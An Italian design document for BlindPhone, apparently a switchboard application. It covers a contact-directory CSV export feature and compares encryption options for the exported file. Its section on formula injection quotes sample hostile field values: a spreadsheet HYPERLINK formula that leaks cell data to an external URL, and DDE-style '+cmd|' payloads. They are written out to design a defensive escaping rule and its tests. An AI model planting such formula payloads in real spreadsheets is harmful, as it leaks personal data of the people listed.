# BlindPhone — Esportare la rubrica in CSV, e come proteggere il file

**Che cosa esportare, in che forma perché il file si rilegga in BlindPhone e si apra in Excel, e quali protezioni crittografiche sono possibili per un file che contiene i recapiti del personale dell'ente**

| | |
|---|---|
| **Versione** | 1.1, 10 dicembre 2026. La 1.0 era la sola analisi; la 1.1 riporta le decisioni prese e che cosa è stato sviluppato nella 1.0.27 (§11) |
| **Ambito** | Il comando che esporta la rubrica locale in un file CSV; le protezioni possibili per il file esportato: password, certificati, protezioni di Windows |
| **Richiesta** | «Aggiungi la funzionalità per esportare la rubrica in formato .csv, valuta e dimmi le possibilità di proteggere il file esportato, con password o altri sistemi crittografici» |
| **Base di codice** | Ramo `codec-opus`, commit `c2a970f`, dopo la 1.0.26.2: `SqliteContactRepository`, `CsvContactSource` e `CsvColumnMapping`, `SourceFlags`, `EncryptedSqlite`, `ConfigurationPolicy`, la scheda Rubrica delle impostazioni e `ContactsWindow` |
| **Stato delle decisioni** | Prese il 10 dicembre 2026 (§9, §11): CSV in chiaro e formato cifrato di BlindPhone (P3), senza ZIP |
| **Stato dei dati** | Il comportamento di BlindPhone è letto nel codice. Quello di Excel, 7-Zip e Windows viene dalla documentazione dei produttori. Ciò che dipende dalle postazioni dell'ente, o da prove non ancora fatte, è marcato **[DA VERIFICARE]** (§10) |

---

## Indice

1. [Sintesi](#1-sintesi)
2. [Che cosa c'è già](#2-che-cosa-cè-già)
3. [Il file CSV: forma e contenuto](#3-il-file-csv-forma-e-contenuto)
4. [I rischi propri di un CSV](#4-i-rischi-propri-di-un-csv)
5. [Le protezioni possibili](#5-le-protezioni-possibili)
6. [Confronto](#6-confronto)
7. [Misure che valgono in ogni caso](#7-misure-che-valgono-in-ogni-caso)
8. [Proposta](#8-proposta)
9. [Decisioni da prendere](#9-decisioni-da-prendere)
10. [Verifiche](#10-verifiche)
11. [Che cosa è stato sviluppato](#11-che-cosa-è-stato-sviluppato)

---

## 1. Sintesi

**L'esportazione in chiaro è semplice, e quasi tutto quello che serve c'è già.** L'archivio sa restituire tutte le voci (`GetAllAsync`), e CsvHelper, che è già una dipendenza, scrive i CSV così come li legge. Il lavoro vero è scegliere la forma del file:

- colonne con i titoli che l'importazione di BlindPhone riconosce da sola, così il file si reimporta su un'altra postazione senza correggere un abbinamento;
- punto e virgola e UTF-8 con BOM, così Excel in italiano lo apre a doppio clic già in colonne e con gli accenti giusti.

**Un CSV non si può proteggere con una password, perché è testo semplice.** Qualunque protezione è un contenitore cifrato attorno al file, e chi lo riceve deve avere un programma che sappia aprirlo. Quindi la scelta non è solo crittografica: dipende da chi riceve il file e da che cosa usa per aprirlo.

**Il file contiene dati personali.** Nomi, interni e reparti, e spesso anche i cellulari dei reperibili e gli indirizzi di posta. Sulla postazione la rubrica sta in un archivio cifrato (`EncryptedSqlite`, AES-256). Un CSV in chiaro su una chiavetta, o allegato a un messaggio, lo legge chiunque.

Le protezioni possibili:

| Protezione | Chi apre il file | Forza | Nuove dipendenze | Sforzo (stima) | Raccomandazione |
|---|---|---|---|---|---|
| **P1.** **ZIP cifrato AES-256** (formato WinZip AE-2) con password, che contiene il CSV | 7-Zip, WinRAR, WinZip, PeaZip. **Non** Esplora file di Windows | Buona con una password lunga e casuale; debole con una password scelta a memoria (§5.1) | Nessuna, se lo scrive BlindPhone | 1,5–2 giorni | **Sì: è la forma protetta da offrire** |
| **P2.** **Cartella di lavoro Excel cifrata** (.xlsx con password: AES-256, SHA-512, 100.000 iterazioni) | Excel 2010 e successivi, LibreOffice Calc, senza altri programmi | Ottima | Due librerie | 3–4 giorni | Seconda fase, se chi riceve il file non ha 7-Zip (V1) |
| **P3.** **Formato cifrato di BlindPhone** (AES-256-GCM, chiave ricavata dalla password) | Solo BlindPhone, dall'importazione | Ottima | Nessuna | 1–1,5 giorni | Solo per trasferire la rubrica fra postazioni |
| **P4.** **Cifratura verso un certificato** (CMS/PKCS#7, .p7m) | Chi ha la chiave privata: PowerShell `Unprotect-CmsMessage`, OpenSSL | Ottima, e senza una password da comunicare | Nessuna: la libreria c'è già | 1,5–2 giorni | Solo per enti con una propria infrastruttura di certificati |
| **P5.** Protezioni di Windows (EFS, DPAPI) | Lo stesso utente sulla stessa postazione | Si perde appena il file viene copiato altrove | Nessuna | 0,5 giorni | No |
| **P6.** OpenPGP (Gpg4win) | Chi ha Gpg4win o Kleopatra | Ottima | BouncyCastle | 2–3 giorni | No |
| ZIP con la cifratura tradizionale (ZipCrypto) | Anche Esplora file, nelle versioni passate | **Nessuna**: si rompe in pochi minuti, perché l'intestazione del CSV è nota | — | — | **Mai** |

**La proposta (§8):** l'esportazione in CSV, con le misure di contorno del §7 sempre attive, e la casella «Proteggi con password», che produce lo ZIP AES-256 (P1) con una password generata da BlindPhone. Se l'ente dice che chi riceve il file usa Excel e non può installare 7-Zip (V1), si aggiunge P2. P3 e P4 solo su richiesta.

---

## 2. Che cosa c'è già

- **Lettura di tutto l'archivio.** `IContactRepository.GetAllAsync` ([SqliteContactRepository.cs:508](../src/BlindPhone.Contacts/SqliteContactRepository.cs:508)) restituisce ogni voce con tutti i campi, numeri compresi. L'archivio è uno solo, quindi l'esportazione contiene le voci di ogni provenienza: file importati, centralino Yeastar, LDAP, SQL Server, Outlook, numeri brevi.
- **CsvHelper 33.1.0**, la libreria con cui l'importazione legge i CSV. Sa anche scriverli, e ha una protezione contro le formule nei campi (`InjectionOptions`), che però qui non va bene così com'è (§4.2).
- **L'importazione dei CSV** ([CsvContactSource.cs](../src/BlindPhone.Contacts/CsvContactSource.cs)). Riconosce dal contenuto il delimitatore e la codifica: prima il BOM UTF-8, poi l'UTF-8 valido, poi Windows-1252. Abbina le colonne dai titoli con `CsvColumnMapping.GuessByName` ([CsvContactSource.cs:157](../src/BlindPhone.Contacts/CsvContactSource.cs:157)), che prova prima la corrispondenza esatta. Legge i contrassegni sì/no con `SourceFlags.IsTrue` ([SourceFlags.cs:24](../src/BlindPhone.Contacts/SourceFlags.cs:24)): 1, true, si, sì, yes, y.
- **L'archivio cifrato** ([EncryptedSqlite.cs](../src/BlindPhone.Contacts/EncryptedSqlite.cs)). È in formato SQLCipher 4 (AES-256), con la chiave in `secrets.dat` protetta da DPAPI. Oggi la rubrica non esce mai in chiaro dalla postazione: l'esportazione sarebbe la prima via.
- **Il blocco della scheda Rubrica.** Con un criterio che blocca la sezione Rubrica si spegne tutta la scheda: `SetSectionEnabled(ContactsTab, SettingsSection.Contacts)` ([SettingsWindow.xaml.cs:3270](../src/BlindPhone.App/SettingsWindow.xaml.cs:3270)). Un pulsante messo lì segue il blocco senza codice in più.
- **I salvataggi su file che esistono già**, come il riepilogo diagnostico ([SettingsWindow.xaml.cs:1800](../src/BlindPhone.App/SettingsWindow.xaml.cs:1800)) e la guida. Usano `SaveFileDialog` con un nome proposto che contiene la data e annunciano l'esito con `Report`. Un errore diventa «Verifica i permessi sulla cartella scelta». La conferma prima di un'azione sulla rubrica intera c'è già per «Svuota la rubrica» ([SettingsWindow.xaml.cs:7022](../src/BlindPhone.App/SettingsWindow.xaml.cs:7022)), e dice quante voci tocca.
- **Le primitive crittografiche.** Ci sono già:
  - PBKDF2, che oggi deriva la password del criterio con SHA-256 e 200.000 iterazioni ([ConfigurationPolicyService.cs:37](../src/BlindPhone.Core/Services/ConfigurationPolicyService.cs:37));
  - AES, AES-GCM e HMAC, che sono nel motore .NET 10;
  - `System.Security.Cryptography.Pkcs`, già fra le dipendenze del progetto Contacts.
- **Il riconoscimento dei percorsi di rete.** `ProtectedLocation.IsLocalPath` ([ProtectedLocation.cs:259](../src/BlindPhone.Infrastructure/ProtectedLocation.cs:259)) distingue le cartelle locali da quelle di rete, comprese le unità mappate.
- **Che cosa manca nel motore .NET 10.** `ZipArchive` non sa cifrare. La cifratura degli ZIP risulta annunciata per .NET 11 **[DA VERIFICARE]**. Ma la 11 è una versione a supporto breve, e BlindPhone resta sulla 10, che è a supporto lungo, fino alla 12 ([Directory.Build.props](../Directory.Build.props)).

---

## 3. Il file CSV: forma e contenuto

### 3.1 Forma

- **Punto e virgola come delimitatore.** Excel con le impostazioni italiane usa il punto e virgola come separatore di elenco, quindi a doppio clic apre il file già diviso in colonne. Con la virgola metterebbe ogni riga intera in una colonna sola. L'importazione di BlindPhone riconosce tutti e due.
- **UTF-8 con BOM.** Senza BOM, Excel legge il file come Windows-1252 e «Città» diventa «CittÃ ». L'importazione controlla il BOM per primo.
- **A capo CRLF**, e virgolette solo dove servono. Le gestisce CsvHelper.
- **Nome proposto: `BlindPhone-rubrica-AAAAMMGG-HHMM.csv`**, senza il nome dell'ente o il numero dell'interno: chi trova il file su una chiavetta non deve sapere da dove arriva.
- **Il file non compare a metà.** Si scrive un file temporaneo nella stessa cartella e poi lo si rinomina. Un'esportazione interrotta, per esempio dalla chiavetta tolta, non lascia un CSV a metà col nome giusto.

### 3.2 Colonne

I titoli sono scelti perché `GuessByName` abbini ogni colonna al primo passo, quello della corrispondenza esatta. Ogni riga della tabella è stata controllata sul codice dell'abbinamento.

| Colonna | Campo della voce | Si reimporta | Note |
|---|---|---|---|
| Nominativo | `DisplayName` | sì | |
| Nome | `FirstName` | sì | |
| Cognome | `LastName` | sì | |
| Interno | il primo numero di tipo interno | sì | |
| Telefono | il primo numero d'ufficio | sì | |
| Cellulare | il primo cellulare | sì | |
| Altri numeri | gli altri recapiti (casa, fax, altro, secondi numeri dello stesso tipo), separati da « / » | **no** | L'importazione legge tre numeri, uno per tipo |
| Descrizione | `Category` | sì | |
| Reparto | `Department` | sì | |
| Ente | `Organization` | sì | «Organizzazione» non verrebbe abbinata: `GuessByName` cerca «struttura», «azienda» ed «ente» |
| Qualifica | `JobTitle` | sì | |
| Padiglione | `Building` | sì | |
| Piano | `Floor` | sì | |
| Relativo | `RelatedTo` | sì | |
| Email | `Email` | sì | |
| Pronuncia | `PhoneticName` | sì | |
| Numero breve | «Sì» o «No», dal tipo di voce | sì | `SourceFlags` riconosce «Sì» |
| Note | `Notes` | no | |
| Provenienza | `Source` | no | Da dove arriva la voce: «CSV: rubrica.csv», il centralino, LDAP… |

**Nessuna colonna si chiama «Tipo» o «Categoria».** Il primo passo di `GuessByName` la abbinerebbe alla descrizione al posto della colonna «Descrizione» ([CsvContactSource.cs:329](../src/BlindPhone.Contacts/CsvContactSource.cs:329)). Il tipo di voce (fax, emergenza, numero breve) non serve esportarlo: l'importazione lo ricava dalla descrizione e dal contrassegno del numero breve (`ContactKindRules.Derive`), quindi si ricostruisce da solo.

**Restano fuori i campi della postazione:** preferito, numero rapido, VIP e «non trasferire». Li decide l'operatore su questa postazione, e l'importazione dei CSV non li rilegge. Esportarli farebbe credere che passino a un'altra postazione insieme alla rubrica, e non è così (D4). Resta fuori anche lo stato di presenza, che vale solo per un istante.

### 3.3 Che cosa succede quando si reimporta

- **Su un'altra postazione** il file si importa dalla scheda Rubrica come qualunque CSV, e l'abbinamento è già a posto.
- **Sulla stessa postazione non è un ripristino.** L'importazione dà alle voci la provenienza «CSV: nome del file» e un identificativo ricavato dal nome e dal primo numero ([CsvContactSource.cs:712](../src/BlindPhone.Contacts/CsvContactSource.cs:712)), che non è quello della sorgente originale. Se quella sorgente c'è ancora, per esempio LDAP, le voci risultano doppie. L'esportazione serve per consultare la rubrica, per portarla su un'altra postazione o per consegnarla a chi mantiene il gestionale, non come copia di sicurezza.
- **Le voci che hanno solo recapiti di casa, fax o «altro» non si reimportano.** Il loro numero finisce in «Altri numeri», che l'importazione non legge, e una voce senza numeri viene scartata. Vengono da Outlook e da LDAP, e su una rubrica di ente sono poche. Il conteggio delle voci in questa situazione si può dire nella conferma, se serve.

### 3.4 Quali voci

Tutte, con il conteggio detto prima di salvare (D3). La scelta per provenienza si può aggiungere. I risultati di una ricerca nella finestra Rubrica non sono una base utile, perché si fermano a cinquanta ([ContactsWindow.xaml.cs:104](../src/BlindPhone.App/ContactsWindow.xaml.cs:104)).

### 3.5 Dove sta il comando

Nella scheda Rubrica delle impostazioni, accanto a «Importa la rubrica» e «Svuota la rubrica», con il nome **«Esporta la rubrica…»** (D1). Lì segue il blocco della sezione, e sta con le altre operazioni sulla rubrica intera.

La finestra Rubrica invece è lo strumento di tutti i giorni, aperta da ogni operatore, e nessun criterio la blocca. Un'esportazione da lì scavalcherebbe il blocco deciso dall'amministratore. E un tasto premuto per sbaglio produrrebbe un file con migliaia di voci.

---

## 4. I rischi propri di un CSV

### 4.1 Dati personali fuori dall'archivio cifrato

Sulla postazione la rubrica è cifrata, mentre il CSV no. Bisogna pensare a dove finisce:

- sul desktop;
- su una chiavetta;
- allegato a un messaggio di posta;
- in una cartella condivisa;
- **nel cloud, senza che l'operatore lo sappia.** Su molte installazioni Microsoft 365 la cartella Documenti è sincronizzata con OneDrive (lo spostamento delle cartelle note), e un file salvato lì finisce nel cloud dell'ente **[DA VERIFICARE V5]**.

### 4.2 Formule nascoste nei campi

Quando Excel apre un CSV, prende per una formula il campo che comincia con `=`, `+`, `-` o `@`. La rubrica arriva da sistemi che l'operatore non controlla, come il nominativo scritto in LDAP o la descrizione nel gestionale. Un valore come `=COLLEG.IPERTESTUALE("https://…?"&A2;"Apri")` verrebbe eseguito nell'Excel di chi apre il file esportato, che di solito è l'ufficio informatico, con più privilegi dell'operatore. Le versioni recenti di Excel bloccano i comandi DDE, ma le formule che mandano dati fuori, come quella dell'esempio, funzionano.

**Il rimedio di solito è un apostrofo davanti al campo.** È quello che fa CsvHelper con `InjectionOptions.Escape`, ma la sua regola mette l'apostrofo davanti a ogni numero che comincia con il più: «+39 0521 703111» diventerebbe «'+39 0521 703111», e reimportato sarebbe un numero con un apostrofo davanti.

La regola proposta (D5) è questa:

- l'apostrofo si mette sempre davanti a un campo che comincia con `=`, `@`, una tabulazione o un ritorno a capo;
- davanti a `+` e `-` si mette solo se il resto del campo non è un numero di telefono, cioè non è fatto solo di cifre, spazi e `/ . - ( )`. Così «+39 0521 703111» e il «-» che il centralino scrive negli interni non assegnati restano come sono, mentre `+cmd|…` e `-2+3+cmd|…` ricevono l'apostrofo. Una sequenza di cifre non può chiamare una funzione, quindi lasciarla com'è non fa danni;
- **l'importazione toglie l'apostrofo davanti a `=`, `+`, `-` e `@`**, così il passaggio esportazione–importazione non cambia i dati. È l'unica modifica all'importazione, e tocca soltanto i valori che cominciano con un apostrofo seguito da uno di quei quattro caratteri.

### 4.3 Excel cambia i numeri

Quando apre un CSV a doppio clic, Excel converte in numero i campi fatti di sole cifre:

- «0521703111» perde lo zero iniziale;
- «+39 …» diventa un errore oppure un numero;
- i numeri di più di quindici cifre passano in notazione scientifica.

L'importazione di BlindPhone non ne risente, perché legge il testo. Ma chi apre il file in Excel, lo corregge e lo salva si ritrova i numeri rovinati. I rimedi sono due: aprire il file da *Dati → Da testo/CSV*, indicando le colonne dei numeri come testo, oppure, con Microsoft 365, spegnere la conversione automatica dei dati nelle opzioni di Excel **[DA VERIFICARE V3: versione di Office dell'ente]**. Va scritto nella guida.

Scrivere i numeri come `="0521703111"` aggiusterebbe Excel ma guasterebbe tutti gli altri lettori, compresa l'importazione di BlindPhone: non si fa. P2 risolve il problema alla radice, perché in un file Excel le celle sono dichiarate come testo.

---

## 5. Le protezioni possibili

### 5.1 P1 — ZIP cifrato AES-256

**Che cos'è.** Un archivio .zip con dentro `rubrica.csv`, cifrato con AES-256 nel formato WinZip AE-2, che è lo standard di fatto degli ZIP cifrati.

**Chi lo apre.** 7-Zip, WinRAR, WinZip, PeaZip e Bandizip su Windows; su macOS Keka o The Unarchiver; su Linux 7z. **Non lo apre Esplora file.** Microsoft scrive che l'estrazione integrata in Windows non tratta gli archivi cifrati, e consiglia 7-Zip o WinRAR ([Zip and unzip files](https://support.microsoft.com/en-us/help/14200)). Che cosa dica Esplora file a chi ci prova, e come lo legga NVDA, è da vedere (V4) per scriverlo nella guida.

**La forza.** AES-256 va bene. Il punto debole è il modo in cui il formato ricava la chiave dalla password: PBKDF2-HMAC-SHA1 con 1.000 iterazioni, fisso e non regolabile. Una scheda grafica prova milioni di password al secondo, quindi una password come «Rubrica2026!» dura poco. Una password casuale di venti caratteri (circa 100 bit) resta invece fuori portata. Per questo la proposta è che la password la generi BlindPhone (D8).

**Che cosa resta visibile.** Il nome del file nell'archivio, le dimensioni e la data. Il CSV dentro si chiama semplicemente `rubrica.csv`.

**Come scriverlo.** Le strade sono tre:

- **(a) un piccolo scrittore dentro BlindPhone.** Il formato AE-2 è documentato da WinZip e usa solo primitive che il motore .NET ha già: AES per il contatore, PBKDF2 con SHA-1, HMAC-SHA1 e `DeflateStream`. Sono circa 250 righe con le prove, e nessuna dipendenza nuova, in linea con la prudenza che il progetto ha sempre avuto sulle librerie esterne (si vedano i commenti in [BlindPhone.Contacts.csproj](../src/BlindPhone.Contacts/BlindPhone.Contacts.csproj));
- **(b) SharpZipLib** (licenza MIT). Sa scrivere ZIP AES, ma è mantenuta a rilento, e chi la usa ha segnalato casi in cui l'elemento restava in chiaro quando si impostava la chiave AES senza segnarlo come cifrato ([discussione 506](https://github.com/icsharpcode/SharpZipLib/discussions/506)). È proprio il difetto che non si deve rischiare;
- **(c) `ZipArchive` di .NET 11**, quando BlindPhone cambierà banda.

La raccomandazione è (a).

**Il CSV in chiaro non tocca mai il disco.** Compressione e cifratura si fanno in memoria. La rubrica di un ospedale, diecimila voci, sta in un paio di megabyte.

**ZipCrypto, la cifratura tradizionale degli ZIP, non si offre nemmeno come «compatibilità».** Si rompe con un attacco a testo in chiaro noto: bastano dodici byte di contenuto conosciuto, e la prima riga del nostro CSV, quella dei titoli, la conoscono tutti.

### 5.2 P2 — Cartella di lavoro Excel cifrata

**Che cos'è.** Un file .xlsx con la rubrica in un foglio, protetto come fa Excel con *File → Informazioni → Proteggi cartella di lavoro → Crittografa con password*. Lo standard è ECMA-376 Agile Encryption: AES-256, SHA-512, 100.000 iterazioni.

**Chi lo apre.** Excel 2010 e successivi e LibreOffice Calc, senza altri programmi. La richiesta della password di Excel è una finestra standard, accessibile. Excel per il web non apre le cartelle cifrate **[DA VERIFICARE]**.

**A favore:**

- ricava la chiave in modo molto più robusto di P1;
- i numeri sono celle di testo, quindi il problema del §4.3 sparisce;
- chi riceve il file di solito lo aprirebbe comunque in Excel.

**Contro:**

- **non è un CSV**, che è quello che la richiesta chiede, anche se da Excel lo si salva come CSV in un attimo;
- BlindPhone non importa i file .xlsx: servirebbe anche quello, oppure un passaggio da Excel;
- **servono due dipendenze**: DocumentFormat.OpenXml (MIT, di Microsoft) per il foglio e OpenMcdf (MPL-2.0) per il contenitore OLE in cui Office mette il pacchetto cifrato, più circa 300 righe per il formato di cifratura MS-OFFCRYPTO. In alternativa NPOI (Apache-2.0), che fa tutto ma porta con sé molte altre librerie **[DA VERIFICARE: che NPOI scriva la cifratura Agile]**.

### 5.3 P3 — Formato cifrato di BlindPhone

**Che cos'è.** Un file `.bprubrica` fatto di un'intestazione, il sale, il nonce e il CSV cifrato con AES-256-GCM. La chiave si ricava dalla password con PBKDF2-HMAC-SHA256 a 600.000 iterazioni, il valore raccomandato da OWASP; il criterio di blocco ne usa 200.000.

**Chi lo apre.** Solo BlindPhone, dall'importazione, che riconosce il formato dal contenuto come fa già con i backup.

**A che cosa serve.** A portare la rubrica su un'altra postazione o a conservarne una copia. Non serve a chi deve leggerla in Excel.

### 5.4 P4 — Cifratura verso un certificato

**Che cos'è.** È il formato di S/MIME, CMS EnvelopedData (RFC 5652). Il CSV si cifra con una chiave AES-256 casuale, e quella chiave si cifra a sua volta con la chiave pubblica di uno o più certificati, per esempio quello dell'ufficio sistemi informativi. Non c'è una password da comunicare: lo apre solo chi ha la chiave privata.

**Chi lo apre.** PowerShell con `Unprotect-CmsMessage`, che è già in Windows, e OpenSSL con `cms -decrypt`. BlindPhone potrebbe aprirlo se gli si aggiunge l'importazione. I programmi di firma come GoSign o Dike trattano i .p7m firmati; se sappiano anche decifrarli è **[DA VERIFICARE V7]**.

**Che cosa richiede.** Un certificato di cifratura per chi riceve il file, emesso dall'infrastruttura dell'ente (Active Directory Certificate Services). `Protect-CmsMessage` vuole l'uso «Document Encryption». I certificati delle smart card (CNS, firma) di solito non servono a cifrare **[DA VERIFICARE V7]**.

**L'interfaccia.** La finestra di Windows per scegliere un certificato è poco accessibile **[DA VERIFICARE]**. Conviene che il certificato del destinatario lo indichi l'amministratore nel pacchetto di configurazione, e che l'operatore non debba sceglierlo.

È adatto agli enti con un'infrastruttura di certificati, ed è eccessivo per gli altri.

### 5.5 P5 — Protezioni di Windows

- **EFS** (`File.Encrypt`) cifra il file in modo trasparente per l'utente Windows. Il file si legge solo da quell'utente e su quel PC, ma basta copiarlo su una chiavetta FAT o exFAT, allegarlo a un messaggio o caricarlo nel cloud perché venga decifrato senza avvisi. Su Windows Home non c'è. Protegge solo la copia che resta sul disco, che sulle postazioni della PA è di solito già protetta da BitLocker.
- **DPAPI**, e la sua variante che cifra per un gruppo di Active Directory, produce un file che solo BlindPhone saprebbe leggere. La variante per gruppo vuole un dominio con la chiave KDS. È un caso di nicchia.

Non sono raccomandate.

### 5.6 P6 — OpenPGP

Funziona con una password o con una chiave, usa AES-256 e ricava la chiave in modo robusto. Ma chi riceve il file deve avere Gpg4win o Kleopatra, che nella PA italiana sono poco diffusi, e BlindPhone dovrebbe portarsi dietro BouncyCastle, una libreria molto grande. Non è raccomandata.

---

## 6. Confronto

| | CSV in chiaro | P1 ZIP AES | P2 Excel cifrato | P3 BlindPhone | P4 Certificato |
|---|---|---|---|---|---|
| Si apre senza altri programmi | sì | **no** (7-Zip o simili) | sì (Excel, LibreOffice) | no (solo BlindPhone) | PowerShell, a riga di comando |
| Dentro resta un CSV | sì | sì | no | sì | sì |
| BlindPhone lo reimporta | sì | dopo l'estrazione | no, salvo sviluppo | sì | dopo la decifratura, oppure con sviluppo |
| Password da comunicare | — | sì | sì | sì | **no** |
| Come si ricava la chiave | — | debole, fissa (1.000 iterazioni) | robusta (100.000) | robusta (600.000) | non serve |
| I numeri restano testo in Excel | no (§4.3) | no | **sì** | — | no |
| Nuove dipendenze | no | no | sì, due | no | no |
| Sforzo (stima) | 1–1,5 giorni | +1,5–2 giorni | +3–4 giorni | +1–1,5 giorni | +1,5–2 giorni |

---

## 7. Misure che valgono in ogni caso

1. **Conferma prima di salvare**, come per «Svuota la rubrica». Dice quante voci si stanno esportando e se il file sarà protetto. Senza protezione: «Stai per esportare 2.143 voci con nomi e numeri del personale. Il file non è protetto: chi lo apre legge tutto. Procedere?».
2. **Una riga nel registro diagnostico**: data, numero delle voci, protezione scelta e solo il nome del file, senza il percorso, come fanno gli altri messaggi del registro. Il contenuto non va mai nel registro, e la password nemmeno.
3. **Nessun file temporaneo in chiaro** quando il file è protetto: si cifra in memoria. Il CSV in chiaro passa da un file temporaneo nella stessa cartella e poi si rinomina (§3.1).
4. **La neutralizzazione delle formule** del §4.2.
5. **Un avviso sulle cartelle di rete e su quelle sincronizzate** (D9). Le cartelle di rete le riconosce già `ProtectedLocation.IsLocalPath`; le cartelle sincronizzate con OneDrive si riconoscono dalla variabile d'ambiente `OneDrive`. L'avviso dice: «La cartella scelta è in rete: il file sarà leggibile da chi accede alla cartella».
6. **La password non si conserva.** Non va nelle impostazioni né nel registro, e si mostra una volta sola. Se l'operatore la copia, va ricordato che la cronologia degli appunti di Windows (Windows+V) la tiene.
7. **La guida in linea** (argomento Rubrica) spiega che cosa contiene il file, come aprirlo in Excel senza rovinare i numeri, con che programma si apre lo ZIP cifrato e che la password va comunicata per un'altra via, per esempio a voce al telefono, e mai nello stesso messaggio del file.
8. **Niente nella telemetria**, oltre a quello che si raccoglie già.

**Per le postazioni già installate non cambia niente**, finché nessuno preme il pulsante nuovo. L'unica modifica a un comportamento esistente è l'apostrofo tolto all'importazione (§4.2), che tocca soltanto i valori che cominciano con un apostrofo seguito da `=`, `+`, `-` o `@`.

---

## 8. Proposta

**Prima fase: CSV, con ZIP AES-256 su richiesta dell'operatore. Circa 3 giorni.**

- **`ContactCsvExporter`**, nel progetto Contacts. Scrive su un flusso, con le colonne del §3.2, il punto e virgola, l'UTF-8 con BOM e la neutralizzazione del §4.2.
- **`EncryptedZipWriter`** (AE-2), nel progetto Contacts. Scrive un elemento solo, compresso con deflate, cifrato con AES-256 e autenticato con HMAC-SHA1, senza mai scrivere il CSV in chiaro sul disco.
- **L'importazione** toglie l'apostrofo davanti a `=`, `+`, `-` e `@`.
- **La scheda Rubrica delle impostazioni** riceve il pulsante «Esporta la rubrica…», che apre una piccola finestra accessibile con:
  - il conteggio delle voci;
  - la casella «Proteggi con password (archivio ZIP cifrato)» (D7);
  - la password generata, in un campo di sola lettura che lo screen reader legge carattere per carattere, con i pulsanti «Copia la password» e «Scegli una password» (D8);
  - poi la finestra di salvataggio di Windows, con la conferma e gli avvisi del §7.
- **Gli annunci**, per esempio: «Rubrica esportata: 2.143 voci in BlindPhone-rubrica-20261210-1030.zip, protetta da password».
- **Le prove automatiche:**
  - esportazione e reimportazione con `CsvColumnMapping.Guess` e `CsvContactSource.LoadAsync`, campo per campo;
  - i casi della neutralizzazione: «+39 …», «-», «=…», «+cmd|…», «@SOMMA(…)»;
  - lo ZIP riletto con la password giusta e rifiutato con quella sbagliata;
  - una prova di interoperabilità con 7-Zip, che gira solo dove 7-Zip è installato.
- **La guida** (argomento Rubrica) e le note della versione.

**Seconda fase, su richiesta:**

- **P2**, se V1 dice che chi riceve il file non ha 7-Zip;
- **P3**, per spostare la rubrica fra postazioni;
- **P4**, per gli enti con un'infrastruttura di certificati;
- **un criterio dedicato** (D2 b): esportazione consentita, consentita solo protetta, oppure vietata.

---

## 9. Decisioni da prendere

| # | Decisione | Opzioni | Raccomandazione |
|---|---|---|---|
| **D1** | Dove sta il comando | (a) Impostazioni → Rubrica; (b) anche nella finestra Rubrica | (a): segue il blocco della sezione, e un tasto premuto per sbaglio nell'uso di tutti i giorni non produce un file con tutta la rubrica |
| **D2** | Chi può esportare | (a) chi può modificare la scheda Rubrica, cioè segue il blocco che c'è già; (b) in più un criterio dedicato: consentita, solo protetta, vietata | (a) adesso; (b) se un ente lo chiede (circa mezza giornata) |
| **D3** | Quali voci | (a) tutte; (b) a scelta per provenienza | (a), con il conteggio detto prima |
| **D4** | Preferiti, numeri rapidi, VIP, «non trasferire» | (a) non si esportano; (b) si esportano come informazione, senza reimportarli; (c) si esportano e l'importazione li rilegge | (a): farebbero credere che passino a un'altra postazione |
| **D5** | Formule nei campi | (a) la regola del §4.2, con l'apostrofo tolto all'importazione; (b) la regola di CsvHelper, con l'apostrofo anche davanti ai «+39»; (c) nessuna | (a) |
| **D6** | Protezioni offerte | (a) solo CSV in chiaro; (b) CSV + P1; (c) CSV + P1 + P3; (d) CSV + P2; (e) altre combinazioni | (b) |
| **D7** | La casella «Proteggi con password» all'apertura | (a) già spuntata; (b) da spuntare | (a): chi non ci pensa esce con il file protetto, e chi deve consegnarlo in chiaro toglie la spunta e sente la conferma del §7 |
| **D8** | La password | (a) solo generata da BlindPhone: 20 caratteri in gruppi di quattro, senza caratteri ambigui come 0 e O o 1 e I; (b) solo scelta dall'operatore, almeno 16 caratteri, scritta due volte; (c) generata di partenza, con la possibilità di sceglierla | (c) |
| **D9** | Cartelle di rete e sincronizzate | (a) avviso; (b) blocco; (c) niente | (a) |

---

## 10. Verifiche

| # | Che cosa verificare | Perché conta | Chi |
|---|---|---|---|
| **V1** | Chi riceverà il file, e se 7-Zip o WinRAR sono presenti o installabili sulle sue postazioni | Decide fra P1 e P2 | Ente |
| **V2** | Lo ZIP prodotto si apre con la versione di 7-Zip in uso nell'ente e con WinRAR, e NVDA legge la richiesta della password | Interoperabilità e accessibilità di P1 | Sviluppo, poi l'ente su una postazione |
| **V3** | Excel dell'ente apre il CSV a doppio clic già in colonne e con gli accenti; come mostra un campo che comincia con l'apostrofo, in Excel e in LibreOffice; se c'è l'opzione per spegnere la conversione automatica | Forma del file e testo della guida | Sviluppo, poi l'ente |
| **V4** | Che cosa dice Esplora file di Windows 11 24H2 e 25H2 quando si apre lo ZIP cifrato, e come lo legge NVDA | Testo della guida | Sviluppo |
| **V5** | Se sulle postazioni la cartella Documenti è sincronizzata con OneDrive | Avviso del §7, punto 5 | Ente |
| **V6** | Il parere del responsabile della protezione dei dati: se l'esportazione va annotata nel registro dei trattamenti, e se su alcune postazioni va vietata | D2 | Ente |
| **V7** | Solo per P4: se ci sono certificati di cifratura per il personale, e se GoSign o Dike decifrano i .p7m | Fattibilità di P4 | Ente |

Nessuna di queste verifiche richiede il centralino. Con le decisioni prese (§11) V1, V2, V4 e V7 non servono più: lo ZIP e la cifratura verso un certificato non sono stati sviluppati.

---

## 11. Che cosa è stato sviluppato

Nella 1.0.27, ramo `esportazione-rubrica`.

### 11.1 Le decisioni

La richiesta del committente: «file in chiaro in .csv e file cifrato in formato proprietario BlindPhone», con l'importazione del file cifrato che chiede la password. Rispetto alla proposta del §8 cambia D6: niente ZIP (P1), al suo posto il formato di BlindPhone (P3). Il file cifrato non si apre fuori da BlindPhone, e questo è il punto: serve a portare la rubrica da una postazione all'altra, non a consegnarla a un altro programma. Chi deve consegnarla all'ufficio informatico usa il CSV in chiaro.

Le altre decisioni seguono le raccomandazioni del §9:

| | Decisione |
|---|---|
| **D1** | (a) Il pulsante «Esporta la rubrica», Alt P, sta in fondo alla scheda Rubrica delle impostazioni |
| **D2** | (a) Segue il blocco della scheda Rubrica |
| **D3** | (a) Tutte le voci, con il conteggio detto prima |
| **D4** | (a) Preferiti, numeri rapidi, VIP e «non trasferire» non si esportano |
| **D5** | (a) La regola del §4.2; l'importazione toglie l'apostrofo |
| **D6** | CSV in chiaro + P3, scelta del committente |
